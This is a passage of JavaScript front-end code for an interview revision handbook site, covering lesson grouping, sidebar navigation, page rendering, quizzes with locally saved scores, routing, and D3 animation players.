const esc=s=>String(s).replace(/[&<>"']/g,c=>({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c]));
const KEY='fe-rev-scores-v1';
let SC={};
try{SC=JSON.parse(localStorage.getItem(KEY)||'{}')||{}}catch(e){SC={}}
const saveSC=()=>{try{localStorage.setItem(KEY,JSON.stringify(SC))}catch(e){}};
const VIZ={};
const ANS={};

const GROUPS={
html:[['Foundations',['html-head','html-parse','html-scripts']],['Accessibility',['html-a11y','html-a11yp','html-attrs']],['Images and media',['html-img','html-media']],['Forms and interactive elements',['html-forms','html-native','html-wc']],['SEO and links',['html-seo']]],
css:[['Cascade and selectors',['css-cascade','css-selectors','css-values']],['Box model and layout',['css-box','css-display','css-stack','css-layout','css-recipes']],['Type and motion',['css-type','css-anim']],['Responsive and at scale',['css-modern','css-responsive','css-arch']]],
js:[['Language core',['js-types','js-scope','js-funcs','js-this','js-objects','js-classes','js-values']],['Asynchronous JavaScript',['js-loop','js-async','js-asyncpat','js-iter']],['Robust code',['js-errors','js-modules','js-memory','js-meta']],['Patterns and interview practice',['js-patterns','js-impl','js-output']]],
browser:[['Network',['br-nav','br-net','br-realtime']],['Rendering',['br-render','br-perf']],['DOM and browser APIs',['br-events','br-dom','br-apis','br-i18n']],['Performance and tooling',['br-vitals','br-bundle','br-workers','br-devtools']]],
security:[['Injection and forgery',['sec-xss','sec-csrf']],['Origins, headers and transport',['sec-cors','sec-csp','sec-more','sec-tls']],['Third-party code',['sec-3p']],['Auth, data and checklist',['sec-auth','sec-privacy','sec-checklist']]],
storage:[['Storage APIs',['st-overview','st-cookies','st-web','st-idb']],['Privacy and partitioning',['st-privacy']],['Architecture',['st-offline','st-where','st-live']]],
caching:[['HTTP and CDN caching',['ca-layers','ca-http','ca-strategy','ca-cdn','ca-hints']],['Service workers',['ca-sw','ca-pwa']],['Application caching',['ca-app','ca-next','ca-memo']]],
react:[['Fundamentals',['re-jsx','re-phases','re-state','re-keys','re-class']],['Hooks in depth',['re-hooks','re-effects','re-refs','re-context','re-morehooks','re-customhooks']],['Rendering and performance',['re-fiber','re-rerender','re-perf','re-suspense']],['Patterns and state',['re-patterns','re-statemgmt','re-redux','re-query','re-router','re-ts']],['Async UI and React 19',['re-concurrent','re-errors','re-forms','re-data','re-react19','re-new']],['Server rendering',['re-rsc','re-next']],['Quality',['re-testing','re-a11y','re-security']],['Interview practice',['re-output','re-machine','re-solved']]],
nextjs:[['Foundations',['nx-intro','nx-routing','nx-navigation','nx-rendering']],['Server and data',['nx-rsc','nx-data','nx-cache','nx-cc']],['Mutations and the server layer',['nx-actions','nx-handlers','nx-errors','nx-auth','nx-security']],['Production',['nx-perf','nx-testing','nx-deploy','nx-upgrade','nx-pages']],['Interview practice',['nx-build','nx-case']]],
typescript:[['Foundations',['ts-why','ts-basics','ts-objects','ts-narrowing','ts-functions']],['Generics and type-level programming',['ts-generics','ts-mapped','ts-conditional','ts-utility']],['TypeScript in real projects',['ts-boundaries','ts-config']],['Interview practice',['ts-practice']]],
testing:[['Foundations',['te-strategy','te-unit','te-doubles']],['Components and network',['te-network','te-component']],['In the browser',['te-e2e','te-visual']],['Running a suite',['te-practice']]],
tooling:[['Git',['to-git','to-gitteam']],['Dependencies and builds',['to-npm','to-bundlers','to-transpile']],['Quality and delivery',['to-lint','to-cicd','to-release']]],
scenarios:[['Start here',['sc-method']],['Technical situations',['sc-prod','sc-slow','sc-data','sc-forms','sc-react','sc-next','sc-ui']],['People and projects',['sc-team']]],
rounds:[['Algorithms for frontend',['ir-complexity','ir-patterns','ir-trees']],['Machine coding',['ir-otp','ir-explorer','ir-vanilla']],['Conversations',['ir-behaviour','ir-lead']]],
sysdesign:[['The interview',['sd-intro','sd-req']],['Designing the client',['sd-arch','sd-api','sd-state','sd-perf']],['Case studies',['sd-feed','sd-auto','sd-chat','sd-grid']],['Beyond the core design',['sd-cross','sd-scale']]]};
M.forEach(m=>{
  const g=(GROUPS[m.id]||[]).map(([n,ids])=>[n,ids.map(id=>m.secs.find(x=>x.id===id)).filter(Boolean)]);
  const used=new Set(g.flatMap(x=>x[1].map(y=>y.id)));const rest=m.secs.filter(x=>!used.has(x.id));
  if(rest.length)g.push(['More',rest]);
  m.groups=g.filter(x=>x[1].length);m.secs=m.groups.flatMap(x=>x[1]);
  m.secs.forEach((x,i)=>{x.k=m.n+'.'+(i+1);});
});
const MCOL={html:'#e8590c',css:'#1c7ed6',js:'#e0a800',browser:'#0ca678',security:'#7048e8',storage:'#2f9e44',caching:'#d6336c',react:'#0b9dc8',nextjs:'#5c677d',sysdesign:'#b5651d',typescript:'#3178c6',testing:'#5f9e1f',tooling:'#c2410c',rounds:'#9333ea',scenarios:'#0f766e'};const MC=id=>MCOL[id]||'var(--acc)';
const OPEN=new Set();let RENDERED=null;
const CHEV='<svg width="14" height="14" viewBox="0 0 16 16" aria-hidden="true"><path d="M6 3l5 5-5 5" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"/></svg>';
function sideNav(cur){
  const home=`<li class="mod${cur==='home'?' cur':''}"><div class="mrow"><a class="mlink" href="${H('home')}"${cur==='home'?' aria-current="page"':''}><span class="dot" style="--mc:var(--ink)">0</span><span><span class="rname">Introduction</span><span class="rmeta">Course overview</span></span></a></div></li>`;
  $('#route').innerHTML=home+M.map(m=>{const op=OPEN.has(m.id),c=m.id===cur;
    return `<li class="mod${c?' cur':''}" style="--mc:${MC(m.id)}"><div class="mrow"><a class="mlink" href="${H(m.id)}"${c&&!ACTIVE?' aria-current="page"':''}><span class="dot${SC[m.id]!=null?' done':''}">${m.n}</span><span><span class="rname">${esc(m.title)}</span><span class="rmeta">${m.secs.length} lessons${SC[m.id]!=null?' · quiz '+SC[m.id]+'/'+m.quiz.length:''}</span></span></a><button class="tog" data-t="${m.id}" aria-expanded="${op}" aria-controls="sub-${m.id}" aria-label="${op?'Collapse':'Expand'} ${esc(m.title)} lessons">${CHEV}</button></div>
    <ul class="sub" id="sub-${m.id}"${op?'':' hidden'}>${m.groups.map(([gn,ls])=>`<li class="grp">${esc(gn)}</li>`+ls.map(x=>`<li><a href="${H(x.id)}" data-l="${x.id}"><span>${x.k}</span>${esc(x.h)}</a></li>`).join('')).join('')}<li class="grp">Review</li><li><a class="qz" href="${H('questions-'+m.id)}" data-l="questions-${m.id}"><span>?</span>Interview questions · ${qCount(m)}</a></li>${m.cards.length?`<li><a class="qz" href="${H('cards-'+m.id)}" data-l="cards-${m.id}"><span>F</span>Flashcards · ${m.cards.length} cards</a></li>`:''}<li><a class="qz" href="${H('quiz-'+m.id)}" data-l="quiz-${m.id}"><span>Q</span>Quiz · ${m.quiz.length} questions</a></li></ul></li>`;}).join('');
}

const oneLine=h=>{const t=String(h||'').replace(/<[^>]+>/g,' ').replace(/&lt;/g,'<').replace(/&gt;/g,'>').replace(/&amp;/g,'&').replace(/&quot;/g,'"').replace(/\s+/g,' ').replace(/\s+([,.;:)])/g,'$1').trim();if(t.length<=130)return t;const c=t.slice(0,129);return c.slice(0,c.lastIndexOf(' ')).replace(/[,.;:]$/,'')+'…';};
function modPage(m){
  const i=M.indexOf(m),prev=M[i-1],next=M[i+1],first=m.secs[0];
  return `<header class="mhead band"><div class="wrap">
  <p class="mnum">Module ${m.n} of ${M.length}</p><h1>${esc(m.title)}</h1><p class="lead">${esc(m.lead)}</p>
  <div class="ctrls" style="margin-top:22px"><a class="cta" href="${H(first.id)}">Start with ${first.k} ${esc(first.h)}</a><a class="cta ghost" href="${H('quiz-'+m.id)}">Take the quiz (${m.quiz.length})</a><a class="cta ghost" href="${H('questions-'+m.id)}">All ${qCount(m)} interview questions</a></div>
  </div></header>
  <section class="band"><div class="wrap" style="max-width:1000px"><h2 style="font-size:clamp(24px,3vw,30px)">What this module covers</h2><p style="color:var(--mute);margin:6px 0 0">${m.secs.length} lessons in ${m.groups.length} parts. Each lesson is its own page with theory${m.secs.some(x=>x.viz)?' and, for most, a live visual':''}.</p>
  <div class="ov">${m.groups.map(([gn,ls],gi)=>`<div class="ovp"><p class="ovn">Part ${gi+1}</p><h3>${esc(gn)}</h3><ol>${ls.map(x=>`<li><a href="${H(x.id)}"><span class="mono">${x.k}</span><span>${esc(x.h)}</span>${x.viz?'<em class="badge acc">visual</em>':''}</a><p class="ovd">${esc(oneLine(x.why||x.body))}</p></li>`).join('')}</ol></div>`).join('')}
  <div class="ovp"><p class="ovn">Review</p><h3>Questions, flashcards and quiz</h3><ol><li><a href="${H('questions-'+m.id)}"><span class="mono">?</span><span>${qCount(m)} interview questions</span></a></li>${m.cards.length?`<li><a href="${H('cards-'+m.id)}"><span class="mono">F</span><span>${m.cards.length} flashcards</span></a></li>`:''}<li><a href="${H('quiz-'+m.id)}"><span class="mono">Q</span><span>${m.quiz.length} questions${SC[m.id]!=null?' · best '+SC[m.id]+'/'+m.quiz.length:''}</span></a></li></ol></div></div>
  </div></section>
  <nav class="pnav" aria-label="Module navigation">${prev?`<a href="${H(prev.id)}"><span>Previous module</span><b>${prev.n}. ${esc(prev.title)}</b></a>`:'<a href="'+H('home')+'"><span>Back to</span><b>Route map</b></a>'}${next?`<a href="${H(next.id)}" style="text-align:right"><span>Next module</span><b>${next.n}. ${esc(next.title)}</b></a>`:'<a href="'+H('home')+'" style="text-align:right"><span>Finished</span><b>Route map</b></a>'}</nav>`;
}
function partOf(m,s){const gi=m.groups.findIndex(g=>g[1].includes(s));return [gi,m.groups[gi]];}
function lessonPage(m,s){
  const i=m.secs.indexOf(s),prev=m.secs[i-1],next=m.secs[i+1];const [gi,g]=partOf(m,s);const pi=g[1].indexOf(s);
  const pv=prev?`<a href="${H(prev.id)}"><span>Previous lesson</span><b>${prev.k} ${esc(prev.h)}</b></a>`:`<a href="${H(m.id)}"><span>Back to</span><b>${esc(m.title)} overview</b></a>`;
  const nx=next?`<a href="${H(next.id)}" style="text-align:right"><span>Next lesson${partOf(m,next)[0]!==gi?' · Part '+(partOf(m,next)[0]+1):''}</span><b>${next.k} ${esc(next.h)}</b></a>`:`<a href="${H('quiz-'+m.id)}" style="text-align:right"><span>Module complete</span><b>Take the ${esc(m.title)} quiz</b></a>`;
  return `<header class="lhead band"><div class="wrap">
  <nav class="crumbs" aria-label="Breadcrumb"><a href="${H('home')}">Home</a><span>/</span><a href="${H(m.id)}">${m.n}. ${esc(m.title)}</a><span>/</span><span>Part ${gi+1}: ${esc(g[0])}</span></nav>
  <p class="mnum">${esc(m.title)} · Lesson ${s.k}</p><h1>${esc(s.h)}</h1><div class="lmeta"><span>Part ${gi+1}: ${esc(g[0])} · ${pi+1} of ${g[1].length}</span><span>${Math.max(2,Math.round((lessonBody(s).replace(/<[^>]+>/g,' ').split(/\s+/).length)/220))} min read</span>${s.viz||s.play?`<span class="badge acc">${s.play?'Visual + playground':'Interactive visual'}</span>`:''}</div>${onThisPage(s)}
  <div class="prog" aria-label="Module progress: lesson ${i+1} of ${m.secs.length}">${m.secs.map((x,j)=>`<a href="${H(x.id)}" title="${x.k} ${esc(x.h)}" class="${j<i?'done':j===i?'now':''}"></a>`).join('')}</div>
  </div></header>
  <section class="sec" id="${s.id}" style="padding-top:clamp(24px,3vw,40px)"><div class="wrap">${lessonBody(s)}</div></section>
  <nav class="pnav" aria-label="Lesson navigation">${pv}${nx}</nav>`;
}
function quizPage(m){
  const i=M.indexOf(m),next=M[i+1],last=m.secs[m.secs.length-1];
  return `<header class="lhead band"><div class="wrap"><nav class="crumbs" aria-label="Breadcrumb"><a href="${H('home')}">Home</a><span>/</span><a href="${H(m.id)}">${m.n}. ${esc(m.title)}</a><span>/</span><span>Quiz</span></nav><p class="mnum">Module ${m.n} review</p><h1>Quiz: ${esc(m.title)}</h1><p class="lead" style="margin:12px 0 0">${m.quiz.length} questions. Pick an answer to see the explanation. Your best score is saved.</p></div></header>
  <section class="quiz" id="quiz-${m.id}" style="margin-top:0;border-top:0"><div class="wrap"><div id="qbox"></div></div></section>
  <nav class="pnav" aria-label="Quiz navigation"><a href="${H(last.id)}"><span>Previous lesson</span><b>${last.k} ${esc(last.h)}</b></a>${next?`<a href="${H(next.id)}" style="text-align:right"><span>Next module</span><b>${next.n}. ${esc(next.title)}</b></a>`:'<a href="'+H('home')+'" style="text-align:right"><span>Finished</span><b>Route map</b></a>'}</nav>`;
}

function quiz(m){
  const box=$('#qbox');if(!box)return;
  const st=ANS[m.id]||(ANS[m.id]={});
  const draw=()=>{
    const n=Object.keys(st).length,right=Object.entries(st).filter(([k,v])=>m.quiz[k].a===v).length;
    box.innerHTML=m.quiz.map((q,qi)=>{const ans=st[qi];return `<div class="qcard"><p class="qn">Question ${qi+1} of ${m.quiz.length}</p><p class="qp">${esc(q.q)}</p><div class="qopts">${q.o.map((o,oi)=>{let c='qopt';if(ans!=null){if(oi===q.a)c+=' right';else if(oi===ans)c+=' wrong';}return `<button class="${c}" data-q="${qi}" data-o="${oi}"${ans!=null?' disabled':''}>${esc(o)}</button>`}).join('')}</div>${ans!=null?`<p class="qex"><b>${ans===q.a?'Correct.':'Not quite.'}</b> ${esc(q.e)}</p>`:''}</div>`}).join('')+
    `<div class="qscore"><span class="big">${right}/${m.quiz.length}</span><span>${n<m.quiz.length?`${n} of ${m.quiz.length} answered`:(right===m.quiz.length?'Perfect score. On to the next module.':right>=m.quiz.length-2?'Solid. Revisit the lessons behind the ones you missed.':'Worth another pass through the lessons, then retry.')}${SC[m.id]!=null?` · Best ${SC[m.id]}/${m.quiz.length}`:''}</span><button class="btn" id="qretry">Retry quiz</button></div>`;
    if(n===m.quiz.length){if(SC[m.id]==null||right>SC[m.id]){SC[m.id]=right;saveSC();sideNav(m.id);}}
  };
  box.onclick=e=>{
    const b=e.target.closest('.qopt');
    if(b&&!b.disabled){st[b.dataset.q]=+b.dataset.o;const y=b.closest('.qcard').getBoundingClientRect().top;draw();const c=box.querySelectorAll('.qcard')[b.dataset.q];if(c)window.scrollBy(0,c.getBoundingClientRect().top-y);return;}
    if(e.target.id==='qretry'){for(const k in st)delete st[k];draw();}
  };
  draw();
}

let ACTIVE=null;
let FIRST_DONE=false;
function route(){
  if(PATHMODE&&location.hash.length>1){const hid=location.hash.slice(1);if(hid==='home'||M.some(x=>x.id===hid||'quiz-'+x.id===hid||'cards-'+x.id===hid||x.secs.some(y=>y.id===hid))){history.replaceState(null,'',H(hid));}}
  const h=curId();if(!__ready(h))return;
  let m=M.find(x=>x.id===h),les=null,qz=false;
  if(!m){m=M.find(x=>x.secs.some(y=>y.id===h));if(m)les=m.secs.find(y=>y.id===h);}
  if(!m){m=M.find(x=>'quiz-'+x.id===h);if(m)qz=true;}
  let fc=false;if(!m){m=M.find(x=>'cards-'+x.id===h&&x.cards.length);if(m)fc=true;}
  let iqp=false;if(!m){m=M.find(x=>'questions-'+x.id===h);if(m)iqp=true;}
  const info=!m&&PAGES[h]?h:null;
  if(!m&&!info&&h!=='home'){if(PATHMODE){history.replaceState(null,'',H('home'));route();}else location.replace('#home');return;}
  if(RENDERED!==h){
    RENDERED=h;
    $('#main').style.setProperty('--mc',m?MC(m.id):'var(--acc)');
    $('#main').innerHTML=(info?infoPage(info):!m?home():les?`<div class="doc"><div class="doc-main">${lessonPage(m,les)}</div><aside class="rail" aria-label="On this page"></aside></div>`:iqp?questionsPage(m):qz?quizPage(m):fc?cardsPage(m):modPage(m))+footer(H);if(les)markVisit(les.id);
    if(!PATHMODE||FIRST_DONE){const S=typeof SEO==='object'?SEO:{};document.title=info?PAGES[info].title:!m?(S.home||'Frontend Revision Handbook'):les?(S[les.id]||les.h+': '+m.title+' interview questions'):iqp?qTitle(m,qCount(m)):qz?m.title+' Quiz: '+m.quiz.length+' Interview MCQs with Answers':fc?m.title+' Flashcards: '+m.cards.length+' Quick Revision Cards':(S[m.id]||m.title+' interview questions');}FIRST_DONE=true;
    const __vz=[...document.querySelectorAll('[data-viz]')];if(__vz.length)__d3().then(()=>__vz.forEach(el=>{if(!el.isConnected)return;const f=VIZ[el.dataset.viz];if(!f)return;try{f(el)}catch(err){el.innerHTML='<p class="viz-s">This visual could not load.</p>';console.error(err)}}),()=>__vz.forEach(el=>{el.innerHTML='<p class="viz-s">This visual could not load. Check your connection and reload the page.</p>';}));
    if(qz)quiz(m);
    if(fc)mountCards(m);
    if(les)mountLesson();if(!m&&!info)mountHome();if(iqp)mountQuestions(m);if(info==='mock-interview')mountMock();
    if(les)buildRail(les);enhanceCode();
    const r=$('#resetall');if(r)r.onclick=()=>{SC={};saveSC();RENDERED=null;route();};
    window.scrollTo(0,0);
  }
  ACTIVE=les?les.id:iqp?'questions-'+m.id:qz?'quiz-'+m.id:fc?'cards-'+m.id:null;
  if(m)OPEN.add(m.id);
  sideNav(m?m.id:info||'home');
  if(ACTIVE){const a=document.querySelector(`#route a[data-l="${ACTIVE}"]`);if(a){a.setAttribute('aria-current','page');const side=$('#side');if(window.innerWidth>900){const r=a.getBoundingClientRect(),sr=side.getBoundingClientRect();if(r.top<sr.top+70||r.bottom>sr.bottom-20)side.scrollTop+=r.top-sr.top-sr.height/2;}}}
  closeMenu();
}

function closeMenu(){const sd=$('#side'),bt=$('#menu-btn');if(sd)sd.classList.remove('open');if(bt){bt.setAttribute('aria-expanded','false');bt.setAttribute('aria-label','Open contents');}const sc=$('.scrim');if(sc)sc.classList.remove('on');}
document.addEventListener('click',e=>{
  const bt=e.target.closest('#menu-btn');
  if(bt){const sd=$('#side'),o=!sd.classList.contains('open');sd.classList.toggle('open',o);bt.setAttribute('aria-expanded',o);bt.setAttribute('aria-label',o?'Close contents':'Open contents');let sc=$('.scrim');if(!sc){sc=document.createElement('div');sc.className='scrim';sc.onclick=closeMenu;document.body.appendChild(sc);}sc.classList.toggle('on',o);return;}
  const tg=e.target.closest('.tog');
  if(tg){const id=tg.dataset.t,o=tg.getAttribute('aria-expanded')!=='true';if(o)OPEN.add(id);else OPEN.delete(id);tg.setAttribute('aria-expanded',o);tg.setAttribute('aria-label',(o?'Collapse ':'Expand ')+tg.closest('.mrow').querySelector('.rname').textContent+' lessons');const u=document.getElementById('sub-'+id);if(u)u.hidden=!o;return;}
  const l=e.target.closest('#route a');
  if(l&&l.getAttribute('href')===H(curId())){e.preventDefault();window.scrollTo({top:0,behavior:'smooth'});closeMenu();}
});

document.addEventListener('click',e=>{const a=e.target.closest('[data-go]');if(!a)return;e.preventDefault();const t=document.getElementById(a.dataset.go);if(t)t.scrollIntoView({behavior:'smooth'});});

function hd(el,t,s){el.innerHTML=`<p class="viz-t">${t}</p><p class="viz-s">${s}</p>`;const b=document.createElement('div');el.appendChild(b);return b;}
function segs(parent,label,opts,cur,on){
  const d=document.createElement('div');d.className='ctrls';
  d.innerHTML=(label?`<span class="lbl">${label}</span>`:'')+opts.map(o=>{const v=Array.isArray(o)?o[0]:o,t=Array.isArray(o)?o[1]:o;return `<button class="btn" data-v="${esc(v)}" aria-pressed="${v===cur}">${esc(t)}</button>`}).join('');
  d.onclick=e=>{const b=e.target.closest('button');if(!b)return;d.querySelectorAll('button').forEach(x=>x.setAttribute('aria-pressed',x===b));on(b.dataset.v);};
  parent.appendChild(d);return d;
}
function stepper(body,n,draw){
  const stage=document.createElement('div');body.appendChild(stage);
  const ctl=document.createElement('div');ctl.className='step-ctl';
  ctl.innerHTML='<button class="btn" data-a="p">Previous</button><button class="btn pri" data-a="n">Next step</button><button class="btn" data-a="r">Reset</button><span class="cnt"></span>';
  body.appendChild(ctl);let i=0;
  const r=()=>{draw(i,stage);ctl.querySelector('.cnt').textContent='Step '+(i+1)+' of '+n;ctl.querySelector('[data-a=p]').disabled=i===0;ctl.querySelector('[data-a=n]').textContent=i===n-1?'Start over':'Next step';};
  ctl.onclick=e=>{const a=e.target.closest('button');if(!a)return;const k=a.dataset.a;if(k==='p'&&i>0)i--;else if(k==='n')i=i===n-1?0:i+1;else if(k==='r')i=0;r();};
  r();
}
function el(tag,attrs,html){const e=document.createElement(tag);if(attrs)for(const k in attrs)e.setAttribute(k,attrs[k]);if(html!=null)e.innerHTML=html;return e;}
// The interactive homepage, the About/Privacy pages and reading history.
const VKEY='fe-visited-v1';let VIS={ids:[],last:null,plan:'3d'};
try{const v=JSON.parse(localStorage.getItem(VKEY)||'{}');if(v&&Array.isArray(v.ids))VIS=Object.assign(VIS,v);}catch(e){}
const saveVIS=()=>{try{localStorage.setItem(VKEY,JSON.stringify(VIS))}catch(e){}};
const markVisit=id=>{if(!VIS.ids.includes(id))VIS.ids.push(id);VIS.last=id;saveVIS();};
const findLesson=id=>{for(const m of M){const s=m.secs.find(x=>x.id===id);if(s)return{m,s};}return null;};
const qCount=m=>m.secs.reduce((t,s)=>t+(s.iq||[]).length,0);
function planHTML(p){
  if(!p.days)return `<ol class="pl-mods">${M.map(m=>{const n=m.secs.filter(s=>VIS.ids.includes(s.id)).length;return `<li><a href="${H(m.secs[0].id)}" style="--mc:${MC(m.id)}"><b>${esc(m.title)}</b><span>${n?n+' of '+m.secs.length+' opened':m.secs.length+' lessons'}</span></a></li>`}).join('')}</ol>`;
  return `<ol class="pl-days${p.days.length>3?' many':''}">${p.days.map(([t,ids],i)=>`<li><h3><span>Day ${i+1}</span>${esc(t)}</h3><ul>${ids.map(id=>{const f=findLesson(id);return f?`<li><a href="${H(id)}" style="--mc:${MC(f.m.id)}"${VIS.ids.includes(id)?' class="seen"':''}>${esc(f.s.h)}${VIS.ids.includes(id)?'<span class="vh"> (opened)</span>':''}</a></li>`:''}).join('')}</ul></li>`).join('')}</ol>`;
}
function home(){
  const total=M.reduce((t,m)=>t+m.secs.length,0),qs=M.reduce((t,m)=>t+qCount(m),0),last=VIS.last&&findLesson(VIS.last);
  return `<section class="hero2"><div class="h-text"><h1>Revise frontend for your next interview</h1>
  <p class="lead">${total} visual lessons and ${qs.toLocaleString('en-IN')} interview questions with answers, from HTML to system design. Free, with no sign-up.</p>
  <div class="hero-actions">${last?`<a class="cta" href="${H(last.s.id)}">Continue: ${esc(last.s.h)}</a><a class="cta ghost" href="#plans" data-go="plans">Revision plans</a>`:`<a class="cta" href="#plans" data-go="plans">Choose a revision plan</a><a class="cta ghost" href="${H('mock-interview')}">Try a mock interview</a>`}</div></div>
  <div class="pz" id="pz" aria-live="polite"></div></section>
  <section class="h-sec" id="plans"><h2>How much time do you have?</h2><div class="pl-tabs" role="group" aria-label="Revision plan">${PLANS.map(p=>`<button data-plan="${p.id}" aria-pressed="${p.id===VIS.plan}">${p.tab}</button>`).join('')}</div><div id="planbox"></div></section>
  <section class="h-sec"><h2>Practise the questions</h2><p class="pl-note">Read every question for a topic, or start a <a href="${H('mock-interview')}">mock interview</a> that asks them in random order.</p><ul class="q-links">${M.map(m=>`<li><a href="${H('questions-'+m.id)}" style="--mc:${MC(m.id)}">${esc(m.title)} <span>${qCount(m)}</span></a></li>`).join('')}</ul></section>
  <section class="h-sec"><h2>All modules</h2>${HGROUPS.map(([t,s,ids])=>`<div class="mg"><div class="mg-h"><h3>${t}</h3><p>${s}</p></div><ul>${ids.map(id=>{const m=M.find(x=>x.id===id);return `<li><a href="${H(id)}" style="--mc:${MC(id)}"><span class="mg-t">${esc(m.title)}</span><span class="mg-m">${esc(m.meta)}</span><span class="mg-n">${m.secs.length} lessons, ${qCount(m)} questions${SC[id]!=null?`<br>Quiz best ${SC[id]}/${m.quiz.length}`:''}</span></a></li>`}).join('')}</ul></div>`).join('')}
  ${Object.keys(SC).length?'<p style="margin:20px 0 0"><button class="btn" id="resetall">Reset all quiz scores</button></p>':''}</section>`;
}
function mountHome(){
  const box=$('#pz'),pb=$('#planbox');if(!box)return;let i=0,pick=null;
  const draw=()=>{const p=PUZZLES[i];
    box.innerHTML=`<p class="pz-q">${esc(p.q)}</p><pre class="nocopy"><code>${esc(p.code)}</code></pre><div class="pz-o">${p.o.map((o,k)=>`<button data-k="${k}"${pick!=null?' disabled':''} class="${pick==null?'':k===p.a?'right':k===pick?'wrong':''}">${esc(o)}</button>`).join('')}</div>${pick==null?'':`<p class="pz-e"><b>${pick===p.a?'Correct.':'Not quite. The answer is '+esc(p.o[p.a])+'.'}</b> ${esc(p.e)}</p>`}<div class="pz-f">${pick==null?'<span>A typical interview question. Pick an answer.</span>':`<a href="${H(p.l)}">Read about ${esc(p.t)}</a>`}<button data-next>${pick==null?'Skip':'Next question'}</button></div>`;};
  box.onclick=e=>{const b=e.target.closest('[data-k]');if(b&&!b.disabled){pick=+b.dataset.k;draw();const n=box.querySelector('.pz-f a');if(n)n.focus({preventScroll:true});return;}
    if(e.target.closest('[data-next]')){i=(i+1)%PUZZLES.length;pick=null;draw();box.querySelector('[data-k]').focus({preventScroll:true});}};
  draw();
  const plan=()=>{const p=PLANS.find(x=>x.id===VIS.plan)||PLANS[0];pb.innerHTML=`<p class="pl-note">${p.note}</p>`+planHTML(p);document.querySelectorAll('[data-plan]').forEach(b=>b.setAttribute('aria-pressed',b.dataset.plan===p.id));};
  $('.pl-tabs').onclick=e=>{const b=e.target.closest('[data-plan]');if(b){VIS.plan=b.dataset.plan;saveVIS();plan();}};
  plan();
}
const infoPage=k=>`<header class="lhead"><h1>${PAGES[k].h}</h1></header><div class="sec"><div class="prose">${PAGES[k].html}</div>${k==='mock-interview'?'<div id="mock"></div>':''}</div>`;
const LES={};M.forEach(m=>m.secs.forEach(x=>{LES[x.id]=x;x.mod=m;}));
M.forEach(m=>{m.cards=m.secs.flatMap(x=>(x.cards||[]).map((c,i)=>({id:x.id+':'+i,f:c[0],b:c[1],k:x.k,h:x.h})));});
const RM=()=>window.matchMedia&&matchMedia('(prefers-reduced-motion: reduce)').matches;
const HAS_D3=()=>typeof window.d3!=='undefined';
const noD3=b=>{b.insertAdjacentHTML('beforeend','<p class="viz-s">The animation library (D3) did not load, so this visual is unavailable. Check your connection and reload.</p>');};

function ctlBar(){
  const c=document.createElement('div');c.className='pctl';
  c.innerHTML=`<button class="btn pri" data-p="play" aria-label="Play">Play</button><button class="btn" data-p="prev" aria-label="Previous step">‹</button><button class="btn" data-p="next" aria-label="Next step">›</button><input type="range" min="0" value="0" aria-label="Scrub through the animation"><select aria-label="Speed"><option value="0.5">0.5×</option><option value="1" selected>1×</option><option value="2">2×</option></select><span class="pcnt"></span>`;
  return c;
}
function stepPlayer(body,o){
  if(!HAS_D3())return noD3(body);
  const fig=document.createElement('div');fig.className='anim';fig.style.height=o.h+'px';body.appendChild(fig);
  const svg=d3.select(fig).append('svg').attr('width','100%').attr('height',o.h);
  const cap=document.createElement('div');cap.className='step-note';cap.setAttribute('aria-live','polite');
  const c=ctlBar();body.appendChild(c);body.appendChild(cap);
  const n=o.states.length,rg=c.querySelector('input'),pb=c.querySelector('[data-p=play]');rg.max=n-1;
  let i=0,timer=null,speed=1;
  const show=(k,anim)=>{i=k;const d=anim&&!RM()?Math.round((o.dur||650)/speed):0;o.render(svg,o.states[k],d,fig.clientWidth||600,k);cap.innerHTML=o.states[k].cap;rg.value=k;c.querySelector('.pcnt').textContent=(k+1)+' / '+n;};
  const stop=()=>{clearTimeout(timer);timer=null;pb.textContent='Play';pb.setAttribute('aria-label','Play');};
  const tick=()=>{if(i>=n-1){stop();return;}show(i+1,true);timer=setTimeout(tick,(o.states[i].t||2200)/speed);};
  pb.onclick=()=>{if(timer){stop();return;}if(i>=n-1)show(0,false);pb.textContent='Pause';pb.setAttribute('aria-label','Pause');timer=setTimeout(tick,500/speed);};
  c.querySelector('[data-p=prev]').onclick=()=>{stop();if(i>0)show(i-1,true);};
  c.querySelector('[data-p=next]').onclick=()=>{stop();if(i<n-1)show(i+1,true);};
  rg.oninput=()=>{stop();show(+rg.value,true);};
  c.querySelector('select').onchange=e=>{speed=+e.target.value;};
  let lastW=0;const ro=new ResizeObserver(()=>{const w=fig.clientWidth;if(Math.abs(w-lastW)>4){lastW=w;show(i,false);}});ro.observe(fig);
  show(0,false);
  return {show,svg,get i(){return i}};
}
function timePlayer(body,o){
  if(!HAS_D3())return noD3(body);
  const fig=document.createElement('div');fig.className='anim';fig.style.height=o.h+'px';body.appendChild(fig);
  const svg=d3.select(fig).append('svg').attr('width','100%').attr('height',o.h);
  const c=ctlBar();c.querySelector('[data-p=prev]').remove();c.querySelector('[data-p=next]').remove();body.appendChild(c);
  const cap=document.createElement('div');cap.className='step-note';body.appendChild(cap);
  const rg=c.querySelector('input'),pb=c.querySelector('[data-p=play]');rg.max=1000;
  let t=0,tm=null,speed=1,start=0,t0=0;
  const draw=()=>{const W=fig.clientWidth||600;o.draw(svg,t,W);rg.value=Math.round(t*1000);c.querySelector('.pcnt').textContent=Math.round(t*(o.ms||1000))+' ms';if(o.caption)cap.innerHTML=o.caption(t);};
  const stop=()=>{if(tm){tm.stop();tm=null;}pb.textContent='Play';};
  pb.onclick=()=>{if(tm){stop();return;}if(t>=1)t=0;if(RM()){t=1;draw();return;}pb.textContent='Pause';start=0;t0=t;tm=d3.timer(e=>{t=Math.min(1,t0+e*speed/(o.duration||5000));draw();if(t>=1)stop();});};
  rg.oninput=()=>{stop();t=+rg.value/1000;draw();};
  c.querySelector('select').onchange=e=>{speed=+e.target.value;if(tm){stop();pb.onclick();}};
  const ro=new ResizeObserver(draw);ro.observe(fig);
  draw();
  return {set(v){t=v;draw();},replay(){stop();t=0;pb.onclick();},redraw:draw};
}

let PGN=0;
window.addEventListener('message',e=>{const d=e.data;if(!d||typeof d!=='object'||!d.pg)return;const out=document.querySelector(`[data-pgout="${d.pg}"]`);if(!out)return;const fr=document.querySelector(`iframe[data-pg="${d.pg}"]`);if(fr&&e.source!==fr.contentWindow)return;
